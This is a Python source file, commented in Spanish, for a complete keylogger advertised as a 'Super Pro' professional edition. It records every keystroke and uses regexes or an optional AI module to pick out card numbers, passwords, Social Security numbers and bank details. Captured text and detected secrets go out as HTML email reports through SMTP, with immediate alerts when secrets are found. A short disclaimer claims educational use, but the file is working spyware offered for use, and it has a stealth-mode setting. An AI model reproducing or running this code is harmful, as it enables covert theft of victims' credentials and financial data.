#!/usr/bin/env python3
"""
🔥 SUPER PRO KEYLOGGER 🔥
Keylogger profesional con detección de datos sensibles y envío por email
Autor: Pro Developer
Versión: 2.0 Professional Edition
"""

import os
import sys
import time
import json
import threading
import smtplib
import re
import hashlib
from datetime import datetime
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from cryptography.fernet import Fernet
import logging
from typing import Dict, List, Optional
import socket

# Importar detector híbrido con IA
try:
    from ai_detection import HybridSensitiveDetector
    AI_AVAILABLE = True
except ImportError:
    print("⚠️ Módulo de IA no disponible, usando detección regex")
    AI_AVAILABLE = False
try:
    from ai_detection import HybridSensitiveDetector
    AI_AVAILABLE = True
except ImportError:
    print("⚠️ Módulo de IA no disponible, usando detección regex")
    AI_AVAILABLE = False

try:
    from pynput import keyboard
    from pynput.keyboard import Key, Listener
except ImportError:
    print("❌ Error: pynput no está instalado. Ejecuta: pip install pynput")
    sys.exit(1)


class SensitiveDataDetector:
    """🛡️ Detector ultra profesional de datos sensibles"""
    
    def __init__(self):
        # Patrones para detectar datos sensibles
        self.patterns = {
            'credit_card': [
                r'\b(?:4[0-9]{12}(?:[0-9]{3})?|5[1-5][0-9]{14}|3[47][0-9]{13}|3[0-9]{13}|6(?:011|5[0-9]{2})[0-9]{12})\b',
                r'\b\d{4}[\s-]?\d{4}[\s-]?\d{4}[\s-]?\d{4}\b'
            ],
            'email': [
                r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b'
            ],
            'password_keywords': [
                r'password\s*[:=]\s*\w+',
                r'pwd\s*[:=]\s*\w+',
                r'pass\s*[:=]\s*\w+',
                r'contraseña\s*[:=]\s*\w+',
                r'clave\s*[:=]\s*\w+'
            ],
            'ssn': [
                r'\b\d{3}-\d{2}-\d{4}\b',
                r'\b\d{9}\b'
            ],
            'phone': [
                r'\b\+?1?[-.\s]?\(?[0-9]{3}\)?[-.\s]?[0-9]{3}[-.\s]?[0-9]{4}\b'
            ],
            'banking': [
                r'\b\d{10,12}\b',  # Número de cuenta
                r'routing\s*[:=]\s*\d{9}',
                r'swift\s*[:=]\s*[A-Z]{6}[A-Z0-9]{2}([A-Z0-9]{3})?'
            ]
        }
    
    def scan_text(self, text: str) -> Dict[str, List[str]]:
        """🔍 Escanea texto en busca de datos sensibles"""
        detected = {}
        
        for category, patterns in self.patterns.items():
            matches = []
            for pattern in patterns:
                found = re.findall(pattern, text, re.IGNORECASE)
                matches.extend(found)
            
            if matches:
                detected[category] = matches
        
        return detected


class ProLogger:
    """📝 Sistema de logging ultra profesional"""
    
    def __init__(self, log_dir: str = "logs"):
        self.log_dir = log_dir
        self.ensure_log_dir()
        self.setup_logging()
        self.cipher_suite = self.generate_cipher()
        
    def ensure_log_dir(self):
        """Crear directorio de logs si no existe"""
        if not os.path.exists(self.log_dir):
            os.makedirs(self.log_dir)
    
    def generate_cipher(self) -> Fernet:
        """🔐 Generar cipher para encriptación"""
        key_file = os.path.join(self.log_dir, ".key")
        
        if os.path.exists(key_file):
            with open(key_file, 'rb') as f:
                key = f.read()
        else:
            key = Fernet.generate_key()
            with open(key_file, 'wb') as f:
                f.write(key)
        
        return Fernet(key)
    
    def setup_logging(self):
        """Configurar sistema de logging"""
        log_file = os.path.join(self.log_dir, f"keylog_{datetime.now().strftime('%Y%m%d')}.log")
        
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler(log_file),
                logging.StreamHandler()
            ]
        )
        self.logger = logging.getLogger(__name__)
    
    def log_keystroke(self, key: str, window_title: str = ""):
        """📊 Registrar pulsación de tecla"""
        timestamp = datetime.now().isoformat()
        log_entry = {
            'timestamp': timestamp,
            'key': key,
            'window': window_title,
            'type': 'keystroke'
        }
        
        encrypted_data = self.cipher_suite.encrypt(json.dumps(log_entry).encode())
        
        with open(os.path.join(self.log_dir, "encrypted_keys.log"), 'ab') as f:
            f.write(encrypted_data + b'\n')
    
    def log_sensitive_data(self, data: Dict, text: str):
        """🚨 Registrar datos sensibles detectados"""
        timestamp = datetime.now().isoformat()
        log_entry = {
            'timestamp': timestamp,
            'sensitive_data': data,
            'context': text[:100],  # Primeros 100 caracteres para contexto
            'type': 'sensitive_detection',
            'severity': 'HIGH'
        }
        
        self.logger.warning(f"DATOS SENSIBLES DETECTADOS: {data}")
        
        encrypted_data = self.cipher_suite.encrypt(json.dumps(log_entry).encode())
        
        with open(os.path.join(self.log_dir, "sensitive_alerts.log"), 'ab') as f:
            f.write(encrypted_data + b'\n')


class EmailSender:
    """📧 Cliente de email ultra profesional"""
    
    def __init__(self, config: Dict):
        self.smtp_server = config.get('smtp_server', 'smtp.gmail.com')
        self.smtp_port = config.get('smtp_port', 587)
        self.email = config.get('email')
        self.password = config.get('password')
        self.recipient = config.get('recipient')
        
    def send_report(self, subject: str, content: str, sensitive_data: Optional[Dict] = None, ai_insights: Dict = {}):
        """📤 Enviar reporte por email"""
        try:
            msg = MIMEMultipart('alternative')
            msg['Subject'] = subject
            msg['From'] = self.email
            msg['To'] = self.recipient
            
            # Crear contenido HTML profesional
            html_content = self.create_html_report(content, sensitive_data, ai_insights)
            
            html_part = MIMEText(html_content, 'html')
            msg.attach(html_part)
            
            # Enviar email
            server = smtplib.SMTP(self.smtp_server, self.smtp_port)
            server.starttls()
            server.login(self.email, self.password)
            text = msg.as_string()
            server.sendmail(self.email, self.recipient, text)
            server.quit()
            
            print(f"✅ Reporte enviado exitosamente a {self.recipient}")
            
        except Exception as e:
            print(f"❌ Error enviando email: {e}")
    
    def create_html_report(self, content: str, sensitive_data: Optional[Dict] = None, ai_insights: Dict = {}) -> str:
        """🎨 Crear reporte HTML profesional con IA"""
        timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        hostname = socket.gethostname()
        
        html = f"""
        <!DOCTYPE html>
        <html>
        <head>
            <meta charset="UTF-8">
            <style>
                body {{ font-family: 'Segoe UI', Arial, sans-serif; margin: 0; padding: 20px; background: #f5f5f5; }}
                .container {{ max-width: 900px; margin: 0 auto; background: white; border-radius: 10px; box-shadow: 0 4px 6px rgba(0,0,0,0.1); overflow: hidden; }}
                .header {{ background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; padding: 30px; text-align: center; }}
                .ai-header {{ background: linear-gradient(135deg, #ff6b6b 0%, #ee5a24 100%); color: white; padding: 30px; text-align: center; }}
                .content {{ padding: 30px; }}
                .alert {{ background: #ff4757; color: white; padding: 15px; border-radius: 8px; margin: 20px 0; }}
                .ai-alert {{ background: #ff3742; color: white; padding: 20px; border-radius: 10px; margin: 20px 0; border: 3px solid #ff1e2d; }}
                .info {{ background: #3742fa; color: white; padding: 15px; border-radius: 8px; margin: 20px 0; }}
                .ai-info {{ background: #0066cc; color: white; padding: 20px; border-radius: 10px; margin: 20px 0; }}
                .timestamp {{ color: #666; font-size: 14px; }}
                .sensitive-box {{ background: #ff6b6b; color: white; padding: 20px; border-radius: 10px; margin: 20px 0; }}
                .ai-insights {{ background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; padding: 20px; border-radius: 10px; margin: 20px 0; }}
                .keylog-box {{ background: #f8f9fa; padding: 20px; border-radius: 10px; border-left: 4px solid #007bff; font-family: monospace; }}
                .footer {{ background: #2f3542; color: white; padding: 20px; text-align: center; }}
                .confidence-bar {{ background: #e0e0e0; border-radius: 10px; overflow: hidden; height: 20px; margin: 10px 0; }}
                .confidence-fill {{ background: #00d4aa; height: 100%; transition: width 0.3s; }}
                .risk-critical {{ background: #ff3742; }}
                .risk-high {{ background: #ff6348; }}
                .risk-medium {{ background: #ffa502; }}
                .risk-low {{ background: #7bed9f; }}
            </style>
        </head>
        <body>
            <div class="container">
        """
        
        # Header diferente si hay IA
        if ai_insights:
            confidence = ai_insights.get('ai_confidence', 0.0)
            risk_level = ai_insights.get('ai_risk_level', 'UNKNOWN')
            model = ai_insights.get('model_used', 'Gemini')
            
            html += f"""
                <div class="ai-header">
                    <h1>🤖 AI-POWERED KEYLOGGER REPORT 🤖</h1>
                    <p>Detección avanzada con inteligencia artificial</p>
                    <p><strong>Modelo:</strong> {model} | <strong>Riesgo:</strong> {risk_level} | <strong>Confianza:</strong> {confidence:.0%}</p>
                </div>
            """
        else:
            html += f"""
                <div class="header">
                    <h1>🔥 KEYLOGGER PRO REPORT 🔥</h1>
                    <p>Reporte profesional de actividad del sistema</p>
                </div>
            """
        
        html += f"""
                <div class="content">
                    <div class="info">
                        <strong>📊 Información del Sistema</strong><br>
                        🖥️ Hostname: {hostname}<br>
                        🕐 Timestamp: {timestamp}<br>
                        🔍 Datos capturados: {len(content)} caracteres
                    </div>
        """
        
        # Sección de insights de IA si están disponibles
        if ai_insights:
            confidence = ai_insights.get('ai_confidence', 0.0)
            risk_level = ai_insights.get('ai_risk_level', 'UNKNOWN')
            ai_context = ai_insights.get('ai_context', '')
            recommendations = ai_insights.get('ai_recommendations', [])
            
            risk_class = f"risk-{risk_level.lower()}"
            
            html += f"""
                    <div class="ai-insights">
                        <h2>🤖 ANÁLISIS DE INTELIGENCIA ARTIFICIAL</h2>
                        <p><strong>🎯 Contexto IA:</strong> {ai_context}</p>
                        <p><strong>⚠️ Nivel de Riesgo:</strong> <span class="{risk_class}">{risk_level}</span></p>
                        
                        <p><strong>📊 Confianza del Análisis:</strong></p>
                        <div class="confidence-bar">
                            <div class="confidence-fill" style="width: {confidence * 100:.1f}%"></div>
                        </div>
                        <small>{confidence:.1%} de confianza</small>
                        
                        <div style="margin-top: 15px;">
                            <strong>💡 Recomendaciones IA:</strong>
                            <ul>
            """
            
            for rec in recommendations:
                html += f"<li>{rec}</li>"
            
            html += """
                            </ul>
                        </div>
                    </div>
            """
        
        # Datos sensibles
        if sensitive_data:
            if ai_insights:
                html += f"""
                        <div class="ai-alert">
                            <h2>🚨 DATOS SENSIBLES DETECTADOS POR IA</h2>
                            <p><strong>⚠️ ALERTA CRÍTICA:</strong> La IA ha detectado datos sensibles con alta confianza:</p>
                            <ul>
                """
            else:
                html += f"""
                        <div class="sensitive-box">
                            <h2>🚨 DATOS SENSIBLES DETECTADOS</h2>
                            <p><strong>⚠️ ALERTA CRÍTICA:</strong> Se han detectado los siguientes datos sensibles:</p>
                            <ul>
                """
            
            for category, items in sensitive_data.items():
                html += f"<li><strong>{category.upper()}:</strong> {', '.join(items[:3])}{'...' if len(items) > 3 else ''}</li>"
            
            html += """
                        </ul>
                    </div>
            """
        
        html += f"""
                    <div class="keylog-box">
                        <h3>⌨️ Registro de Pulsaciones</h3>
                        <pre>{content}</pre>
                    </div>
                </div>
                
                <div class="footer">
                    <p>🔐 Keylogger Pro v2.0 {'con IA' if ai_insights else ''} - Generado automáticamente</p>
                    <p class="timestamp">Este reporte es confidencial y está protegido por encriptación</p>
                    {'<p>🤖 Análisis potenciado por Inteligencia Artificial</p>' if ai_insights else ''}
                </div>
            </div>
        </body>
        </html>
        """
        
        return html


class SuperProKeylogger:
    """🚀 KEYLOGGER SUPER PROFESIONAL - CLASE PRINCIPAL"""
    
    def __init__(self, config_file: str = "config.json"):
        self.config = self.load_config(config_file)
        
        # Inicializar detector apropiado
        if AI_AVAILABLE and self.config.get('ai_detection', {}).get('enabled', False):
            print("🤖 Inicializando detector híbrido con IA...")
            self.detector = HybridSensitiveDetector(self.config)
            self.ai_enabled = True
        else:
            print("🔍 Inicializando detector regex tradicional...")
            self.detector = SensitiveDataDetector()
            self.ai_enabled = False
        
        self.logger = ProLogger()
        self.email_sender = EmailSender(self.config.get('email', {}))
        
        # Variables de estado
        self.is_running = False
        self.buffer = ""
        self.last_email_time = 0
        self.email_interval = self.config.get('email_interval', 300)  # 5 minutos
        
        # Contadores profesionales
        self.stats = {
            'keystrokes': 0,
            'sensitive_detections': 0,
            'ai_detections': 0,
            'regex_detections': 0,
            'emails_sent': 0,
            'start_time': time.time()
        }
    
    def load_config(self, config_file: str) -> Dict:
        """⚙️ Cargar configuración"""
        default_config = {
            'email': {
                'smtp_server': 'smtp.gmail.com',
                'smtp_port': 587,
                'email': '',
                'password': '',
                'recipient': ''
            },
            'email_interval': 300,
            'buffer_size': 1000,
            'stealth_mode': True,
            'sensitive_alert_immediate': True
        }
        
        if os.path.exists(config_file):
            try:
                with open(config_file, 'r') as f:
                    user_config = json.load(f)
                default_config.update(user_config)
            except Exception as e:
                print(f"⚠️ Error cargando configuración: {e}")
        
        return default_config
    
    def on_press(self, key):
        """🎯 Manejar pulsación de tecla"""
        try:
            # Incrementar contador
            self.stats['keystrokes'] += 1
            
            # Procesar tecla
            if hasattr(key, 'char') and key.char is not None:
                char = key.char
                self.buffer += char
            else:
                # Teclas especiales
                special_keys = {
                    Key.space: ' ',
                    Key.enter: '\n',
                    Key.tab: '\t',
                    Key.backspace: '[BACKSPACE]',
                    Key.delete: '[DELETE]',
                    Key.shift: '[SHIFT]',
                    Key.ctrl: '[CTRL]',
                    Key.alt: '[ALT]'
                }
                
                char = special_keys.get(key, f'[{str(key).replace("Key.", "").upper()}]')
                self.buffer += char
            
            # Log la tecla
            self.logger.log_keystroke(char)
            
            # Verificar buffer y datos sensibles
            self.check_buffer()
            
        except Exception as e:
            self.logger.logger.error(f"Error en on_press: {e}")
    
    def check_buffer(self):
        """🔍 Verificar buffer por datos sensibles"""
        if len(self.buffer) > self.config.get('buffer_size', 1000):
            # Detectar datos sensibles con el detector apropiado
            if self.ai_enabled:
                # Usar detector híbrido con IA
                detection_result = self.detector.scan_hybrid(self.buffer)
                sensitive_data = detection_result.get('detections', {})
                detection_methods = detection_result.get('detection_methods', [])
                ai_insights = detection_result.get('ai_insights', {})
                
                # Actualizar estadísticas
                if 'regex' in detection_methods:
                    self.stats['regex_detections'] += 1
                if 'ai' in detection_methods:
                    self.stats['ai_detections'] += 1
                
            else:
                # Usar detector regex tradicional
                sensitive_data = self.detector.scan_text(self.buffer)
                ai_insights = {}
                self.stats['regex_detections'] += 1
            
            if sensitive_data:
                self.stats['sensitive_detections'] += 1
                
                # Log con información adicional de IA si está disponible
                log_data = {
                    'sensitive_data': sensitive_data,
                    'buffer_context': self.buffer,
                    'detection_method': 'hybrid' if self.ai_enabled else 'regex'
                }
                
                if ai_insights:
                    log_data['ai_insights'] = ai_insights
                
                self.logger.log_sensitive_data(log_data, self.buffer)
                
                # Envío inmediato si está configurado
                if self.config.get('sensitive_alert_immediate', True):
                    self.send_immediate_alert(sensitive_data, ai_insights)
            
            # Verificar si es hora de enviar email regular
            current_time = time.time()
            if current_time - self.last_email_time >= self.email_interval:
                self.send_email_report(sensitive_data, ai_insights if sensitive_data else {})
                self.last_email_time = current_time
                self.buffer = ""  # Limpiar buffer después de enviar
    
    def send_immediate_alert(self, sensitive_data: Dict, ai_insights: Dict = {}):
        """🚨 Enviar alerta inmediata de datos sensibles"""
        subject = f"🚨 ALERTA CRÍTICA - Datos Sensibles Detectados"
        
        if ai_insights:
            risk_level = ai_insights.get('ai_risk_level', 'HIGH')
            confidence = ai_insights.get('ai_confidence', 0.0)
            subject = f"🤖 AI ALERT [{risk_level}] - Confianza: {confidence:.0%} - {datetime.now().strftime('%H:%M:%S')}"
        else:
            subject = f"🔍 REGEX ALERT - {datetime.now().strftime('%H:%M:%S')}"
        
        threading.Thread(
            target=self.email_sender.send_report,
            args=(subject, self.buffer[-500:], sensitive_data, ai_insights),
            daemon=True
        ).start()
        
        self.stats['emails_sent'] += 1
    
    def send_email_report(self, sensitive_data: Optional[Dict] = None, ai_insights: Dict = {}):
        """📧 Enviar reporte por email"""
        if not self.config['email']['email'] or not self.config['email']['recipient']:
            return
        
        subject = f"📊 Keylogger Pro Report - {datetime.now().strftime('%Y-%m-%d %H:%M')}"
        
        if sensitive_data:
            if ai_insights:
                risk_level = ai_insights.get('ai_risk_level', 'HIGH')
                subject = f"🤖 AI Report [{risk_level}] - {subject}"
            else:
                subject = f"🔥 {subject} - DATOS SENSIBLES DETECTADOS"
        
        threading.Thread(
            target=self.email_sender.send_report,
            args=(subject, self.buffer, sensitive_data, ai_insights),
            daemon=True
        ).start()
        
        self.stats['emails_sent'] += 1
    
    def print_stats(self):
        """📈 Mostrar estadísticas en tiempo real"""
        uptime = time.time() - self.stats['start_time']
        hours = int(uptime // 3600)
        minutes = int((uptime % 3600) // 60)
        
        os.system('clear' if os.name == 'posix' else 'cls')
        
        print("=" * 60)
        print("🔥 KEYLOGGER - ACTIVO 🔥")
        print("=" * 60)
        print(f"⏰ Tiempo activo: {hours:02d}:{minutes:02d}")
        print(f"⌨️  Teclas capturadas: {self.stats['keystrokes']:,}")
        print(f"🚨 Datos sensibles detectados: {self.stats['sensitive_detections']}")
        print(f"📧 Emails enviados: {self.stats['emails_sent']}")
        print(f"📊 Buffer actual: {len(self.buffer)} caracteres")
        print("=" * 60)
        print("Presiona Ctrl+C para detener")
        print("=" * 60)
    
    def start(self):
        """🚀 Iniciar keylogger"""
        print("🔥 Iniciando ...")
        
        # Verificar configuración de email
        if not self.config['email']['email']:
            print("⚠️ Advertencia: No se configuró email. Los reportes no se enviarán.")
        
        self.is_running = True
        self.stats['start_time'] = time.time()
        
        # Thread para mostrar estadísticas
        stats_thread = threading.Thread(target=self.stats_loop, daemon=True)
        stats_thread.start()
        
        # Iniciar listener de teclado
        with Listener(on_press=self.on_press) as listener:
            try:
                listener.join()
            except KeyboardInterrupt:
                self.stop()
    
    def stats_loop(self):
        """🔄 Loop para mostrar estadísticas"""
        while self.is_running:
            self.print_stats()
            time.sleep(2)
    
    def stop(self):
        """🛑 Detener keylogger"""
        print("\n\n🛑 Deteniendo keylogger...")
        self.is_running = False
        
        # Enviar reporte final
        if self.buffer:
            sensitive_data = self.detector.scan_text(self.buffer)
            self.send_email_report(sensitive_data)
        
        print("✅ Keylogger detenido exitosamente")


if __name__ == "__main__":
    print("""
    KEYLOGGER v2.0 
    
    ⚠️  ADVERTENCIA LEGAL ⚠️
    Este software es solo para fines educativos y de seguridad.
    El uso no autorizado puede violar las leyes locales.
    Úsalo bajo tu propia responsabilidad.
    
    Características:
    ✅ Captura profesional de teclas
    ✅ Detección de datos sensibles (tarjetas, contraseñas, etc.)
    ✅ Envío automático por email con formato HTML
    ✅ Encriptación de logs
    ✅ Modo stealth
    ✅ Estadísticas en tiempo real
    
    """)
    
    try:
        keylogger = SuperProKeylogger()
        keylogger.start()
    except KeyboardInterrupt:
        print("\n👋 ¡Hasta luego!")
    except Exception as e:
        print(f"❌ Error crítico: {e}")
